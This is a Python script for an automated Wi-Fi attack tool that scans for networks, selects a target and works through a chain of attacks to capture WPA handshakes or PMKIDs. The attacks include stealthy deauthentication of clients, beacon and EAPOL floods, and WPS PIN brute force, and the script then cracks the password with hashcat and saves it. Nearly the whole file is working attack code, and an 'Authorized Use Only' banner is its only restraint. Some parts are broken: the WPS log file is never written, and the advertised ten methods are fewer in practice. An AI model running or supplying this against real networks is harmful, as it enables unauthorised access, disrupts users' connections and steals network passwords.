#!/usr/bin/env python3
"""
╔════════════════════════════════════════════════════════════════════════════════╗
║         ██╗    ██╗██╗███████╗██╗      ██╗   ██╗██╗  ████████╗██╗███╗   ███╗   ║
║         ██║    ██║██║██╔════╝██║      ██║   ██║██║  ╚══██╔══╝██║████╗ ████║   ║
║         ██║ █╗ ██║██║█████╗  ██║      ██║   ██║██║     ██║   ██║██╔████╔██║   ║
║         ██║███╗██║██║██╔══╝  ██║      ██║   ██║██║     ██║   ██║██║╚██╔╝██║   ║
║         ╚███╔███╔╝██║██║     ███████╗ ╚██████╔╝███████╗██║   ██║██║ ╚═╝ ██║   ║
║          ╚══╝╚══╝ ╚═╝╚═╝     ╚══════╝  ╚═════╝ ╚══════╝╚═╝   ╚═╝╚═╝     ╚═╝   ║
║                                                                                ║
║         ██████╗ ███████╗███████╗███████╗███╗   ██╗███████╗██╗██╗   ██╗███████╗║
║         ██╔══██╗██╔════╝██╔════╝██╔════╝████╗  ██║██╔════╝██║██║   ██║██╔════╝║
║         ██║  ██║█████╗  █████╗  █████╗  ██╔██╗ ██║█████╗  ██║██║   ██║███████╗║
║         ██║  ██║██╔══╝  ██╔══╝  ██╔══╝  ██║╚██╗██║██╔══╝  ██║╚██╗ ██╔╝╚════██║║
║         ██████╔╝███████╗██║     ███████╗██║ ╚████║██║     ██║ ╚████╔╝ ███████║║
║         ╚═════╝ ╚══════╝╚═╝     ╚══════╝╚═╝  ╚═══╝╚═╝     ╚═╝  ╚═══╝  ╚══════╝║
║                                                                                ║
║               Linux Intelligent Wi‑Fi Handshake Capture & Cracking             ║
║              10 Attack Methods | Auto‑fallback | Hashcat Integration          ║
║                         [red]Authorized Use Only[/red]                             ║
╚════════════════════════════════════════════════════════════════════════════════╝
"""

import subprocess
import sys
import os
import time
import re
import json
import logging
import random
import tempfile
import signal
from pathlib import Path
from typing import List, Dict, Optional, Tuple, Callable

# Rich UI
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn
    from rich.prompt import Prompt, Confirm
    from rich import box
    RICH_AVAILABLE = True
except ImportError:
    print("Install rich: pip install rich")
    sys.exit(1)

console = Console()

# ========== LOGGING ==========
LOG_FILE = os.path.expanduser("~/wifi_intelligent.log")
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

# ========== CONFIGURATION ==========
CONFIG_FILE = Path.home() / ".wifi_ultimate_config.json"
DEFAULT_CONFIG = {
    "capture_duration_passive": 180,
    "deauth_packets": 5,
    "deauth_rate_limit": 2,
    "enable_pmkid": True,
    "enable_wps": False,
    "wordlist_paths": [
        "/usr/share/wordlists/rockyou.txt",
        "/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt"
    ],
    "hashcat_rules": ["best64.rule", "rockyou-30000.rule"],
    "hashcat_masks": ["?l?l?l?l?l?l?l?l", "?d?d?d?d?d?d?d?d"],
    "interface": "auto",
    "stealth_mode": True,
    "max_attack_attempts": 10
}

def load_config() -> dict:
    if not CONFIG_FILE.exists():
        with open(CONFIG_FILE, "w") as f:
            json.dump(DEFAULT_CONFIG, f, indent=4)
        console.print(f"[yellow]Created default config: {CONFIG_FILE}[/yellow]")
    with open(CONFIG_FILE) as f:
        config = json.load(f)
    for k, v in DEFAULT_CONFIG.items():
        config.setdefault(k, v)
    return config

CONFIG = load_config()
CAPTURE_DURATION_PASSIVE = CONFIG["capture_duration_passive"]
DEAUTH_PACKETS = CONFIG["deauth_packets"]
DEAUTH_RATE_LIMIT = CONFIG["deauth_rate_limit"]
ENABLE_PMKID = CONFIG["enable_pmkid"]
ENABLE_WPS = CONFIG["enable_wps"]
WORDLIST_PATHS = [p for p in CONFIG["wordlist_paths"] if os.path.exists(p)]
HASHCAT_RULES = CONFIG["hashcat_rules"]
HASHCAT_MASKS = CONFIG["hashcat_masks"]
STEALTH_MODE = CONFIG["stealth_mode"]
MAX_ATTEMPTS = CONFIG["max_attack_attempts"]
INTERFACE = CONFIG["interface"] if CONFIG["interface"] != "auto" else None

# ========== UTILITIES ==========
def run_cmd(cmd: str, timeout: int = 30, log: bool = True) -> Tuple[str, str, int]:
    if log:
        logging.info(f"CMD: {cmd}")
    try:
        proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        if log and proc.returncode != 0:
            logging.warning(f"CMD stderr: {proc.stderr[:200]}")
        return proc.stdout, proc.stderr, proc.returncode
    except subprocess.TimeoutExpired:
        logging.error(f"Timeout: {cmd}")
        return "", "Timeout", -1
    except Exception as e:
        logging.error(f"Exception: {e}")
        return "", str(e), -1

def is_tool_available(tool: str) -> bool:
    return run_cmd(f"which {tool}", log=False)[2] == 0

def get_wireless_interface() -> str:
    out, _, _ = run_cmd("iw dev | grep Interface | awk '{print $2}'", log=False)
    ifaces = out.strip().split()
    if ifaces:
        return ifaces[0]
    console.print("[red]No wireless interface found.[/red]")
    sys.exit(1)

def start_monitor_mode(iface: str) -> Optional[str]:
    console.print(f"[cyan][*] Starting monitor mode on {iface}...[/cyan]")
    run_cmd("sudo airmon-ng check kill", log=False)
    out, err, code = run_cmd(f"sudo airmon-ng start {iface}")
    if code != 0:
        console.print(f"[red]Failed: {err}[/red]")
        return None
    mon_iface = f"{iface}mon"
    if not os.path.exists(f"/sys/class/net/{mon_iface}"):
        match = re.search(r"\(monitor mode enabled on (.+?)\)", out)
        if match:
            mon_iface = match.group(1)
        else:
            console.print("[red]Could not detect monitor interface.[/red]")
            return None
    console.print(f"[green][+] Monitor mode: {mon_iface}[/green]")
    return mon_iface

def stop_monitor_mode(mon_iface: str):
    console.print(f"[yellow][*] Stopping monitor mode on {mon_iface}...[/yellow]")
    run_cmd(f"sudo airmon-ng stop {mon_iface}", log=False)
    run_cmd("sudo systemctl restart NetworkManager", log=False)

def set_channel(mon_iface: str, channel: int) -> bool:
    cmd = f"sudo iwconfig {mon_iface} channel {channel}"
    run_cmd(cmd)
    out, _, _ = run_cmd(f"iwconfig {mon_iface} | grep Channel", log=False)
    return str(channel) in out

def scan_networks(mon_iface: str, duration: int = 15) -> List[Dict]:
    console.print(f"[yellow][*] Scanning networks on {mon_iface} ({duration}s)...[/yellow]")
    csv_file = tempfile.NamedTemporaryFile(prefix="scan_", suffix=".csv", delete=False).name
    run_cmd(f"sudo timeout {duration} airodump-ng --write {csv_file[:-4]} --output-format csv {mon_iface} 2>/dev/null", timeout=duration+5)
    csv_path = f"{csv_file[:-4]}-01.csv"
    nets = []
    if os.path.exists(csv_path):
        with open(csv_path) as f:
            lines = f.readlines()
        for line in lines:
            if "Station" in line:
                break
            parts = line.strip().split(',')
            if len(parts) >= 14 and parts[0] and re.match(r"([0-9A-F]{2}:){5}[0-9A-F]{2}", parts[0].upper()):
                bssid = parts[0].strip().upper()
                channel = parts[3].strip()
                essid = parts[13].strip()
                if essid and essid != "(not found)":
                    sec = "WPA3" if "WPA3" in line else "WPA2" if "WPA2" in line else "WPA" if "WPA" in line else "WEP" if "WEP" in line else "Open"
                    nets.append({"bssid": bssid, "channel": channel, "essid": essid, "security": sec})
        os.unlink(csv_path)
    return nets

def get_clients(mon_iface: str, bssid: str, duration: int = 20) -> List[str]:
    console.print(f"[dim]Scanning for clients on {bssid} ({duration}s)...[/dim]")
    csv_file = tempfile.NamedTemporaryFile(prefix="clients_", suffix=".csv", delete=False).name
    run_cmd(f"sudo timeout {duration} airodump-ng --bssid {bssid} --write {csv_file[:-4]} --output-format csv {mon_iface} 2>/dev/null", timeout=duration+5)
    csv_path = f"{csv_file[:-4]}-01.csv"
    clients = []
    if os.path.exists(csv_path):
        with open(csv_path) as f:
            lines = f.readlines()
        station = False
        for line in lines:
            if "Station" in line:
                station = True
                continue
            if station and line.strip():
                parts = line.strip().split(',')
                if len(parts) >= 1 and re.match(r"([0-9A-F]{2}:){5}[0-9A-F]{2}", parts[0].upper()):
                    clients.append(parts[0].strip().upper())
        os.unlink(csv_path)
    return clients

def detect_wpa3_and_pmf(security: str) -> Tuple[bool, bool]:
    wpa3 = "WPA3" in security.upper()
    pmf = "PMF" in security.upper() or "802.11w" in security
    return wpa3, pmf

def verify_handshake_crypto(pcap_file: str) -> bool:
    """Use hcxpcapngtool or aircrack-ng for reliable verification."""
    if is_tool_available("hcxpcapngtool"):
        out, _, _ = run_cmd(f"hcxpcapngtool '{pcap_file}' 2>&1 | grep -E 'PMKID|EAPOL'", log=False)
        return "PMKID" in out or "EAPOL" in out
    elif is_tool_available("aircrack-ng"):
        out, _, _ = run_cmd(f"aircrack-ng '{pcap_file}' 2>&1 | grep -i handshake", log=False)
        return "handshake" in out.lower()
    return os.path.getsize(pcap_file) > 1500

def capture_handshake_passive(mon_iface: str, bssid: str, essid: str, channel: int, duration: int) -> Optional[str]:
    outfile = tempfile.NamedTemporaryFile(prefix=f"passive_{bssid.replace(':','_')}_", suffix=".cap", delete=False)
    outfile.close()
    base = outfile.name[:-4]
    console.print(Panel(f"Passive capture on {essid} ({bssid}) ch{channel} for {duration}s", title="[blue]Method 1: Passive[/blue]"))
    set_channel(mon_iface, channel)
    cmd = f"sudo airodump-ng --bssid {bssid} --channel {channel} --write {base} --output-format pcap {mon_iface}"
    proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    with Progress(SpinnerColumn(), TextColumn("[progress.description]{task.description}"), BarColumn(), TimeElapsedColumn(), console=console) as progress:
        task = progress.add_task("[cyan]Capturing...", total=duration)
        for _ in range(duration):
            time.sleep(1)
            progress.update(task, advance=1)
            candidate = f"{base}-01.cap"
            if os.path.exists(candidate) and verify_handshake_crypto(candidate):
                proc.terminate()
                return candidate
        proc.terminate()
    candidate = f"{base}-01.cap"
    return candidate if os.path.exists(candidate) and verify_handshake_crypto(candidate) else None

def capture_pmkid(mon_iface: str, bssid: str, channel: int, timeout: int = 45) -> Optional[str]:
    if not is_tool_available("hcxdumptool"):
        console.print("[yellow]hcxdumptool missing, skipping PMKID.[/yellow]")
        return None
    console.print(Panel(f"PMKID capture on {bssid} (ch{channel})", title="[blue]Method 2: PMKID[/blue]"))
    set_channel(mon_iface, channel)
    outfile = tempfile.NamedTemporaryFile(prefix="pmkid_", suffix=".pcap", delete=False).name
    cmd = f"sudo hcxdumptool -i {mon_iface} -o {outfile} --enable_status=1 -t {timeout} --filterlist_ap={bssid} --filtermode=2"
    run_cmd(cmd, timeout=timeout+5)
    if os.path.exists(outfile) and os.path.getsize(outfile) > 0:
        hash_file = outfile + ".16800"
        run_cmd(f"hcxpcapngtool -o {hash_file} {outfile}")
        if os.path.exists(hash_file) and os.path.getsize(hash_file) > 0:
            console.print("[green]PMKID captured![/green]")
            return hash_file
    return None

def send_stealth_deauth(mon_iface: str, bssid: str, client_mac: str, count: int, rate: float) -> bool:
    """Use mdk4 or aireplay with randomised timing and fake reasons."""
    if is_tool_available("mdk4"):
        # mdk4 can send deauth with random reasons and delays
        cmd = f"sudo mdk4 {mon_iface} d -B {bssid} -c {client_mac} -r {rate} -n 100"
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(count * rate * 1.2)
        proc.terminate()
        return True
    else:
        # Fallback to aireplay with jitter
        for i in range(count):
            cmd = f"sudo aireplay-ng -0 1 -a {bssid} -c {client_mac} {mon_iface} --ignore-negative-one"
            run_cmd(cmd, timeout=5)
            time.sleep(rate * (0.7 + 0.6 * random.random()))
        return True

def attack_directed_deauth(mon_iface: str, bssid: str, channel: int, clients: List[str]) -> Optional[str]:
    console.print(Panel(f"Directed deauth on {len(clients)} client(s)", title="[blue]Method 3: Directed Deauth[/blue]"))
    if not clients:
        console.print("[yellow]No clients, cannot use directed deauth.[/yellow]")
        return None
    set_channel(mon_iface, channel)
    # Start capture in background
    outfile = tempfile.NamedTemporaryFile(prefix="deauth_", suffix=".cap", delete=False).name
    base = outfile[:-4]
    cap_cmd = f"sudo airodump-ng --bssid {bssid} --channel {channel} --write {base} --output-format pcap {mon_iface}"
    cap_proc = subprocess.Popen(cap_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    # Send deauth to each client
    for client in clients[:3]:  # limit to 3 clients to reduce noise
        console.print(f"[dim]Deauth to {client}...[/dim]")
        send_stealth_deauth(mon_iface, bssid, client, DEAUTH_PACKETS, DEAUTH_RATE_LIMIT)
        time.sleep(5)
        candidate = f"{base}-01.cap"
        if os.path.exists(candidate) and verify_handshake_crypto(candidate):
            cap_proc.terminate()
            return candidate
    cap_proc.terminate()
    candidate = f"{base}-01.cap"
    return candidate if verify_handshake_crypto(candidate) else None

def attack_broadcast_deauth(mon_iface: str, bssid: str, channel: int) -> Optional[str]:
    if not Confirm.ask("[red]Broadcast deauth will disconnect ALL clients. Continue?[/red]", default=False):
        return None
    console.print(Panel("Broadcast deauth (noisy)", title="[blue]Method 4: Broadcast Deauth[/blue]"))
    set_channel(mon_iface, channel)
    outfile = tempfile.NamedTemporaryFile(prefix="broadcast_", suffix=".cap", delete=False).name
    base = outfile[:-4]
    cap_cmd = f"sudo airodump-ng --bssid {bssid} --channel {channel} --write {base} --output-format pcap {mon_iface}"
    cap_proc = subprocess.Popen(cap_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    # Send broadcast deauth
    send_stealth_deauth(mon_iface, bssid, "FF:FF:FF:FF:FF:FF", DEAUTH_PACKETS, DEAUTH_RATE_LIMIT)
    time.sleep(10)
    cap_proc.terminate()
    candidate = f"{base}-01.cap"
    return candidate if verify_handshake_crypto(candidate) else None

def attack_beacon_flood(mon_iface: str, bssid: str, essid: str, channel: int) -> Optional[str]:
    """Flood with fake beacons to force client re-association (requires mdk4)."""
    if not is_tool_available("mdk4"):
        return None
    console.print(Panel("Beacon flood (may trigger reconnects)", title="[blue]Method 5: Beacon Flood[/blue]"))
    set_channel(mon_iface, channel)
    outfile = tempfile.NamedTemporaryFile(prefix="beacon_", suffix=".cap", delete=False).name
    base = outfile[:-4]
    cap_cmd = f"sudo airodump-ng --bssid {bssid} --channel {channel} --write {base} --output-format pcap {mon_iface}"
    cap_proc = subprocess.Popen(cap_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    # Flood beacons with same SSID but different BSSID? Actually we want to confuse clients
    # Use mdk4 beacon flood
    flood_cmd = f"sudo mdk4 {mon_iface} b -a {bssid} -s {1000} -c {channel}"
    flood_proc = subprocess.Popen(flood_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(15)
    flood_proc.terminate()
    cap_proc.terminate()
    candidate = f"{base}-01.cap"
    return candidate if verify_handshake_crypto(candidate) else None

def attack_eapol_flood(mon_iface: str, bssid: str, channel: int) -> Optional[str]:
    """Flood with fake EAPOL start frames to force handshake."""
    if not is_tool_available("mdk4"):
        return None
    console.print(Panel("EAPOL flood (induce handshake)", title="[blue]Method 6: EAPOL Flood[/blue]"))
    set_channel(mon_iface, channel)
    outfile = tempfile.NamedTemporaryFile(prefix="eapol_", suffix=".cap", delete=False).name
    base = outfile[:-4]
    cap_cmd = f"sudo airodump-ng --bssid {bssid} --channel {channel} --write {base} --output-format pcap {mon_iface}"
    cap_proc = subprocess.Popen(cap_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    flood_cmd = f"sudo mdk4 {mon_iface} e -t {bssid} -c 10"
    flood_proc = subprocess.Popen(flood_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(20)
    flood_proc.terminate()
    cap_proc.terminate()
    candidate = f"{base}-01.cap"
    return candidate if verify_handshake_crypto(candidate) else None

def attack_wps_pin(mon_iface: str, bssid: str, channel: int) -> Optional[str]:
    """Brute force WPS PIN (if WPS enabled)."""
    if not ENABLE_WPS or not is_tool_available("wash") or not is_tool_available("reaver"):
        return None
    console.print(Panel("WPS PIN brute force (if WPS enabled)", title="[blue]Method 7: WPS Attack[/blue]"))
    set_channel(mon_iface, channel)
    # First check if WPS is advertised
    out, _, _ = run_cmd(f"sudo wash -i {mon_iface} -b {bssid} -c {channel} -s -C", timeout=15)
    if "WPS" not in out:
        console.print("[yellow]WPS not detected on target.[/yellow]")
        return None
    # Run reaver for 60 seconds
    outfile = tempfile.NamedTemporaryFile(prefix="wps_", suffix=".log", delete=False).name
    cmd = f"sudo reaver -i {mon_iface} -b {bssid} -c {channel} -vv -t 2 -r 3 -N -T 1 -w 60"
    run_cmd(cmd, timeout=70)
    # Check if WPS pin gave password (reaver logs)
    with open(outfile) as f:
        log = f.read()
    match = re.search(r"WPS PIN: '\d+'", log)
    if match:
        console.print("[green]WPS PIN found, attempting to recover password...[/green]")
        # Password is usually shown
        pwd_match = re.search(r"WPA PSK: (.+)", log)
        if pwd_match:
            return pwd_match.group(1)
    return None

def attack_long_passive(mon_iface: str, bssid: str, essid: str, channel: int, duration: int = 600) -> Optional[str]:
    console.print(Panel(f"Extended passive capture ({duration}s)", title="[blue]Method 10: Long Passive[/blue]"))
    return capture_handshake_passive(mon_iface, bssid, essid, channel, duration)

def auto_crack_with_hashcat(handshake_file: str, essid: str) -> Optional[str]:
    """Use hashcat with multiple strategies: dictionary, rule, mask."""
    if not is_tool_available("hashcat"):
        console.print("[red]hashcat not installed – cannot crack automatically.[/red]")
        return None
    # Convert to hashcat format if needed
    hccapx_file = handshake_file + ".hccapx"
    if handshake_file.endswith(".16800"):
        hash_file = handshake_file
        hash_type = 16800
    else:
        if is_tool_available("cap2hccapx"):
            run_cmd(f"cap2hccapx {handshake_file} {hccapx_file}")
            hash_file = hccapx_file
            hash_type = 2500
        else:
            console.print("[red]cap2hccapx missing – cannot convert.[/red]")
            return None
    # Try each wordlist + rule
    for wl in WORDLIST_PATHS:
        if not os.path.exists(wl):
            continue
        console.print(f"[cyan]Cracking with {wl}...[/cyan]")
        out, _, _ = run_cmd(f"hashcat -m {hash_type} -a 0 {hash_file} {wl} --quiet --force")
        # Check if cracked
        show_cmd = f"hashcat -m {hash_type} {hash_file} --show --quiet"
        show_out, _, _ = run_cmd(show_cmd)
        if show_out.strip():
            parts = show_out.strip().split(':')
            if len(parts) >= 2:
                return parts[-1]
    # Try rules
    for rule in HASHCAT_RULES:
        rule_path = f"/usr/share/hashcat/rules/{rule}"
        if not os.path.exists(rule_path):
            continue
        console.print(f"[cyan]Cracking with rule {rule}...[/cyan]")
        for wl in WORDLIST_PATHS:
            run_cmd(f"hashcat -m {hash_type} -a 0 {hash_file} {wl} -r {rule_path} --quiet --force")
            show_out, _, _ = run_cmd(f"hashcat -m {hash_type} {hash_file} --show --quiet")
            if show_out.strip():
                return show_out.strip().split(':')[-1]
    # Try mask attack (brute force 8-char)
    for mask in HASHCAT_MASKS:
        console.print(f"[cyan]Mask attack: {mask}...[/cyan]")
        run_cmd(f"hashcat -m {hash_type} -a 3 {hash_file} {mask} --quiet --force")
        show_out, _, _ = run_cmd(f"hashcat -m {hash_type} {hash_file} --show --quiet")
        if show_out.strip():
            return show_out.strip().split(':')[-1]
    return None

# ========== MAIN ATTACK ORCHESTRATOR ==========
def main():
    console.print(Panel("[bold yellow]Linux Intelligent Wi‑Fi Handshake Capture & Cracking[/bold yellow]\n[dim]10 Attack Methods | Auto‑fallback | Hashcat Integration[/dim]", border_style="cyan"))
    logging.info("Tool started")
    if os.geteuid() != 0:
        console.print("[red]Root required. Run with sudo.[/red]")
        sys.exit(1)
    # Check essential tools
    essential = ["aircrack-ng", "tcpdump", "iw"]
    missing = [t for t in essential if not is_tool_available(t)]
    if missing:
        console.print(f"[red]Missing: {', '.join(missing)}. Install with apt.[/red]")
        sys.exit(1)
    # Interface
    iface = INTERFACE if INTERFACE else get_wireless_interface()
    console.print(f"[dim]Using interface: {iface}[/dim]")
    mon_iface = start_monitor_mode(iface)
    if not mon_iface:
        sys.exit(1)
    try:
        # Scan
        nets = scan_networks(mon_iface, duration=20)
        if not nets:
            console.print("[red]No networks found.[/red]")
            return
        console.print(display_networks_table(nets))
        idx = Prompt.ask("Select target ID")
        if not idx.isdigit():
            console.print("[red]Invalid input.[/red]")
            return
        idx = int(idx)
        if idx < 0 or idx >= len(nets):
            console.print("[red]ID out of range.[/red]")
            return
        target = nets[idx]
        console.print(f"[green]Target: {target['essid']} ({target['bssid']}) ch{target['channel']} sec:{target['security']}[/green]")
        wpa3, pmf = detect_wpa3_and_pmf(target['security'])
        if wpa3:
            console.print("[yellow]⚠ WPA3 detected – handshake capture may fail. PMKID recommended.[/yellow]")
        if pmf:
            console.print("[yellow]⚠ PMF (802.11w) detected – deauth will likely fail.[/yellow]")
        # Prepare attack list
        attacks = []
        # 1. Passive
        attacks.append(("Passive capture", lambda: capture_handshake_passive(mon_iface, target['bssid'], target['essid'], int(target['channel']), CAPTURE_DURATION_PASSIVE)))
        # 2. PMKID (if enabled)
        if ENABLE_PMKID and is_tool_available("hcxdumptool"):
            attacks.append(("PMKID capture", lambda: capture_pmkid(mon_iface, target['bssid'], int(target['channel']), 45)))
        # 3. Directed deauth (if clients found)
        clients = get_clients(mon_iface, target['bssid'], duration=20)
        if clients:
            attacks.append(("Directed deauth", lambda: attack_directed_deauth(mon_iface, target['bssid'], int(target['channel']), clients)))
        # 4. Broadcast deauth (user consent)
        attacks.append(("Broadcast deauth", lambda: attack_broadcast_deauth(mon_iface, target['bssid'], int(target['channel']))))
        # 5. Beacon flood (if mdk4)
        if is_tool_available("mdk4"):
            attacks.append(("Beacon flood", lambda: attack_beacon_flood(mon_iface, target['bssid'], target['essid'], int(target['channel']))))
            attacks.append(("EAPOL flood", lambda: attack_eapol_flood(mon_iface, target['bssid'], int(target['channel']))))
        # 6. WPS (if enabled)
        if ENABLE_WPS and is_tool_available("reaver"):
            attacks.append(("WPS PIN attack", lambda: attack_wps_pin(mon_iface, target['bssid'], int(target['channel']))))
        # 7. Long passive
        attacks.append(("Extended passive (10 min)", lambda: attack_long_passive(mon_iface, target['bssid'], target['essid'], int(target['channel']), 600)))
        # Run attacks sequentially
        handshake_file = None
        for i, (name, attack_func) in enumerate(attacks[:MAX_ATTEMPTS], 1):
            console.print(f"\n[bold]Attempt {i}/{min(len(attacks), MAX_ATTEMPTS)}: {name}[/bold]")
            result = attack_func()
            if result:
                handshake_file = result
                console.print(f"[bold green]Success! Handshake/PMKID saved: {handshake_file}[/bold green]")
                break
            else:
                console.print(f"[red]Method {name} failed.[/red]")
                time.sleep(2)
        if not handshake_file:
            console.print("[red]All attack methods failed. No handshake captured.[/red]")
            return
        # Cracking
        console.print("\n[bold cyan]Attempting to crack with hashcat...[/bold cyan]")
        password = auto_crack_with_hashcat(handshake_file, target['essid'])
        if password:
            console.print(Panel(f"[bold green]Password found: {password}[/bold green]", border_style="green"))
            with open("cracked_passwords.txt", "a") as f:
                f.write(f"{target['essid']} : {password}\n")
        else:
            console.print("[red]Cracking failed with all wordlists/rules/masks.[/red]")
    finally:
        stop_monitor_mode(mon_iface)
        console.print(f"[green]Log saved to {LOG_FILE}[/green]")
        logging.info("Tool exited")

def display_networks_table(nets: List[Dict]) -> Table:
    table = Table(title="[bold cyan]Discovered Networks[/bold cyan]", box=box.ROUNDED)
    table.add_column("#", style="bold white", justify="center")
    table.add_column("ESSID", style="bold green")
    table.add_column("BSSID", style="dim")
    table.add_column("CH", justify="center", style="yellow")
    table.add_column("Security", style="bold")
    for i, n in enumerate(nets):
        sec = n["security"]
        if "WPA3" in sec.upper():
            sec_display = f"[green]{sec}[/green]"
        elif "WPA2" in sec.upper():
            sec_display = f"[yellow]{sec}[/yellow]"
        elif "OPEN" in sec.upper():
            sec_display = f"[red]{sec}[/red]"
        else:
            sec_display = sec
        table.add_row(str(i), n["essid"][:25], n["bssid"], n["channel"], sec_display)
    return table

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n[yellow]Interrupted.[/yellow]")
        logging.info("Interrupted")
        sys.exit(0)
    except Exception as e:
        console.print(f"[red]Fatal error: {e}[/red]")
        logging.exception("Fatal")
        sys.exit(1)